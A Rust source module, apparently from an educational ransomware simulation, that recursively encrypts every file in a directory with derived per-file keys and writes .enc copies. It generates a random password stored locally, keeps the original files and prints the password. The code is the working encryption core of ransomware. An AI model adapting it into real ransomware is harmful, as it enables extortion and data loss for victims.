use crate::crypto::aead::encrypt_bytes;
use crate::crypto::kdf::derive_file_key;
use crate::error::RansomError;
use crate::fs::{list_files_recursive, SERVER_PASSWORD_FILE};
use crate::password::pick_random_word;
use crate::store::{ensure_state_with_password, load_state};

use std::fs;
use std::path::{Path, PathBuf};

use zeroize::Zeroize;

fn server_password_path(dir: &Path) -> PathBuf {
    dir.join(SERVER_PASSWORD_FILE)
}

pub fn run(dir: String) -> Result<(), RansomError> {
    let dir_path = Path::new(&dir);

    // If state already exists, we don't want to "re-generate" the password blindly.
    // For our local simulation, we reuse the server password if present.
    let password = if load_state(dir_path)?.is_some() {
        let p = server_password_path(dir_path);
        let pw = fs::read_to_string(&p).map_err(|_| {
            RansomError::InvalidState(format!(
                "State exists but {} missing. Can't recover password in this simulation.",
                p.display()
            ))
        })?;
        pw.trim_end().to_string()
    } else {
        // Fresh infection: generate password from filtered.txt
        let pw = pick_random_word(Path::new("filtered.txt"))?;
        fs::write(server_password_path(dir_path), &pw)?;
        println!("(SIMULATION) Generated password stored in {}", SERVER_PASSWORD_FILE);
        // Optionnel debug: afficher le mot (à toi de décider)
        println!("(SIMULATION) Password: {pw}");
        pw
    };

    // Load or create state using this password
    let st = ensure_state_with_password(dir_path, &password)?;
    println!(
        "State loaded (version={} created_at_unix={})",
        st.version, st.created_at_unix
    );

    // Decrypt MEK
    let mut mek = st.decrypt_mek(&password)?;

    // List files (recursive)
    let files = list_files_recursive(dir_path)?;
    if files.is_empty() {
        println!("No files found in {} (nothing to encrypt).", dir_path.display());
        mek.zeroize();
        return Ok(());
    }

    println!("Encrypting all files in directory: {}", dir_path.display());

    for path in files {
        let rel_path = path
            .strip_prefix(dir_path)
            .map_err(|_| RansomError::InvalidState("Failed to compute relative path".into()))?
            .to_string_lossy()
            .to_string();

        let file_name = path.file_name().unwrap().to_string_lossy().to_string();

        if file_name.ends_with(".enc") || file_name == ".server_password" {
            continue;
        }

        println!(" - Encrypting {rel_path}");

        let mut file_key = derive_file_key(&mek, &rel_path)?;

        let plaintext = fs::read(&path)?;
        let (nonce, ciphertext) = encrypt_bytes(&file_key, &plaintext)?;

        let mut out = Vec::with_capacity(4 + nonce.len() + ciphertext.len());
        out.extend_from_slice(b"CAA1");
        out.extend_from_slice(&nonce);
        out.extend_from_slice(&ciphertext);

        let out_path = path.with_file_name(format!("{file_name}.enc"));
        fs::write(&out_path, out)?;

        println!("   -> {}", out_path.file_name().unwrap().to_string_lossy());

        file_key.zeroize();
    }       

    mek.zeroize();
    println!("Encryption completed (original files kept).");
    Ok(())
}       
